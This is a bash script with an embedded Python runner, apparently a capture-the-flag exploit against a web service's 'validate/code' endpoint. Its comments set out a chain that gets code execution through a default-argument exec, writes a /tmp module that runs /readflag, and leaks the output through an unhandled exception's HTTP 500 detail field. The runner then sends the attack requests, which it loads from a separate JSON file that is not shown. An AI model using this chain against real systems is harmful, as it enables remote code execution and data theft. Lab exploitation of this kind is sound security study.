#!/usr/bin/env bash
# Route A2: validate/code where the flag lands in the HTTP 500 "detail" field.
# validate/code wraps only ModuleNotFoundError around the imports loop, so an
# import that raises anything else escapes the handler and becomes a 500 with
# detail=str(exc). Three requests:
#   1. put /tmp on the server sys.path (default-argument exec)
#   2. write /tmp/lfx.py that calls /readflag and raises with its stdout
#   3. import lfx, which escapes and returns detail="flag{...}"
# Usage: ./run_exfil_a2.sh [BASE_URL]
set -u
BASE="${1:-http://127.0.0.1:17860}"
DIR="$(cd "$(dirname "$0")" && pwd)"

python3 - "$BASE" "$DIR/exfil_a2_validate_import_detail.json" <<'PY'
import json, sys, urllib.request, urllib.error

base, spec_path = sys.argv[1], sys.argv[2]
spec = json.load(open(spec_path))
for i, step in enumerate(spec["steps"], 1):
    req = urllib.request.Request(
        base + step["endpoint"],
        data=json.dumps(step["body"]).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        r = urllib.request.urlopen(req, timeout=30)
        code, body = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        code, body = e.code, e.read().decode()
    print(f"== step {i} {step['endpoint']} ==")
    print(f"HTTP {code}")
    print(body)
PY
